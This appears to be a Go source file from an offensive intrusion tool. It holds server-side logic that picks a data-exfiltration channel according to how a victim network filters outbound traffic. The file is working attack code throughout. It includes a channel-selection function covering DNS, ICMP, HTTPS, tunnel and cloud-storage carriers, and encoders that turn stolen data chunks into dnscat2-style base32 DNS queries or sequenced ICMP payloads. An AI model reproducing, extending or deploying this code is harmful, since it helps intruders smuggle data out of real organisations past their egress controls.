package server

import (
	"encoding/base32"
	"encoding/binary"
	"errors"
	"fmt"
	"sort"
	"strings"
)

// Exfil channels. Every channel carries the same sealed chunks; only the wire
// encoding differs, so a channel switch never changes the artefact format.
const (
	ExfilChannelDNS     = "dns"
	ExfilChannelICMP    = "icmp"
	ExfilChannelHTTPS   = "https"
	ExfilChannelChunked = "chunked"
	ExfilChannelCloud   = "cloud"
)

var exfilChannels = map[string]bool{
	ExfilChannelDNS: true, ExfilChannelICMP: true, ExfilChannelHTTPS: true,
	ExfilChannelChunked: true, ExfilChannelCloud: true,
}

const (
	exfilDNSLabelSize  = 48
	exfilDNSMaxNameLen = 253
	exfilDNSMaxRecords = 16
	exfilDNSMaxDomain  = 253
	exfilICMPMaxData   = 1400
	exfilICMPMagic     = "FXI1"
)

// ExfilFacts is the channel-selection input. Egress and internal reachability
// come from the recorded egress fact (ticket 26); CloudStaging and Allowed are
// operator constraints, not discovery results.
type ExfilFacts struct {
	Egress            string
	InternalReachable bool
	CloudStaging      bool
	Allowed           []string
}

// ExfilChoice names the selected channel and why it fits the facts.
type ExfilChoice struct {
	Channel string
	Reason  string
}

// SelectExfilChannel maps the probe verdict plus detected egress filtering onto
// one channel, deterministically:
//
//	open      -> https, chunked (or cloud staging first when enabled)
//	filtered  -> dns then icmp
//	filtered + internal reachable -> chunked over the bind tunnel
//
// An Allowed set narrows the preference order; a channel that is not in the set
// is never selected. An unknown/absent egress verdict is an error, never a
// guess.
func SelectExfilChannel(f ExfilFacts) (ExfilChoice, error) {
	egress := strings.ToLower(strings.TrimSpace(f.Egress))
	var order []string
	var reason string
	switch egress {
	case EgressOpen:
		reason = "egress open: outbound TCP carries https or a chunked tunnel"
		order = []string{ExfilChannelHTTPS, ExfilChannelChunked}
		if f.CloudStaging {
			order = append([]string{ExfilChannelCloud}, order...)
			reason = "egress open with cloud staging: upload the sealed artefact to object storage"
		}
	case EgressFiltered:
		if f.InternalReachable {
			reason = "egress filtered with an internal segment: carry chunks over the bind tunnel"
			order = []string{ExfilChannelChunked, ExfilChannelDNS, ExfilChannelICMP}
		} else {
			reason = "egress filtered: only protocol-limited carriers remain"
			order = []string{ExfilChannelDNS, ExfilChannelICMP}
		}
	default:
		return ExfilChoice{}, fmt.Errorf("exfil channel: egress verdict %q is not actionable", f.Egress)
	}

	allowed := map[string]bool{}
	for _, c := range f.Allowed {
		c = strings.ToLower(strings.TrimSpace(c))
		if c == "" {
			continue
		}
		if !exfilChannels[c] {
			return ExfilChoice{}, fmt.Errorf("exfil channel: unknown channel %q", c)
		}
		allowed[c] = true
	}
	if len(allowed) > 0 {
		for _, c := range order {
			if allowed[c] {
				return ExfilChoice{Channel: c, Reason: reason + "; selected " + c}, nil
			}
		}
		// An explicit allow list may force a carrier outside the egress default
		// order; pick the lexically first allowed channel so the choice stays
		// deterministic.
		fallback := make([]string, 0, len(allowed))
		for c := range allowed {
			fallback = append(fallback, c)
		}
		sort.Strings(fallback)
		return ExfilChoice{Channel: fallback[0], Reason: reason + "; operator allowed only " + fallback[0]}, nil
	}
	return ExfilChoice{Channel: order[0], Reason: reason + "; selected " + order[0]}, nil
}

// EncodeExfilDNS renders one sealed chunk as dnscat2-style DNS queries: the
// lower-case base32 of the bytes, cut into label-sized pieces under domain.
// Identical input always yields identical queries; oversize input is refused.
func EncodeExfilDNS(payload []byte, domain string) ([]string, error) {
	if len(payload) == 0 {
		return nil, errors.New("exfil dns: empty payload")
	}
	domain = strings.Trim(strings.ToLower(strings.TrimSpace(domain)), ".")
	if err := validExfilDomain(domain); err != nil {
		return nil, err
	}
	encoded := strings.ToLower(base32.StdEncoding.WithPadding(base32.NoPadding).EncodeToString(payload))
	var names []string
	for len(encoded) > 0 {
		n := exfilDNSLabelSize
		if len(encoded) < n {
			n = len(encoded)
		}
		name := encoded[:n] + "." + domain
		encoded = encoded[n:]
		if len(name) > exfilDNSMaxNameLen {
			return nil, fmt.Errorf("exfil dns: query name exceeds %d bytes", exfilDNSMaxNameLen)
		}
		names = append(names, name)
		if len(names) > exfilDNSMaxRecords {
			return nil, fmt.Errorf("exfil dns: payload needs more than %d queries", exfilDNSMaxRecords)
		}
	}
	return names, nil
}

// EncodeExfilICMP prefixes the sealed chunk with a magic value and a sequence
// number so the receiver can order it, and refuses anything over one bounded
// ICMP payload.
func EncodeExfilICMP(payload []byte, seq uint16) ([]byte, error) {
	if len(payload) == 0 {
		return nil, errors.New("exfil icmp: empty payload")
	}
	if len(payload) > exfilICMPMaxData {
		return nil, fmt.Errorf("exfil icmp: payload %d exceeds %d bytes", len(payload), exfilICMPMaxData)
	}
	out := make([]byte, len(exfilICMPMagic)+2+len(payload))
	copy(out, exfilICMPMagic)
	binary.BigEndian.PutUint16(out[len(exfilICMPMagic):], seq)
	copy(out[len(exfilICMPMagic)+2:], payload)
	return out, nil
}

func validExfilDomain(domain string) error {
	if domain == "" || len(domain) > exfilDNSMaxDomain {
		return errors.New("exfil dns: domain length is invalid")
	}
	for _, label := range strings.Split(domain, ".") {
		if label == "" || len(label) > 63 || strings.HasPrefix(label, "-") || strings.HasSuffix(label, "-") {
			return fmt.Errorf("exfil dns: invalid domain label %q", label)
		}
		for _, r := range label {
			switch {
			case r >= 'a' && r <= 'z', r >= '0' && r <= '9', r == '-':
			default:
				return fmt.Errorf("exfil dns: invalid domain label %q", label)
			}
		}
	}
	return nil
}
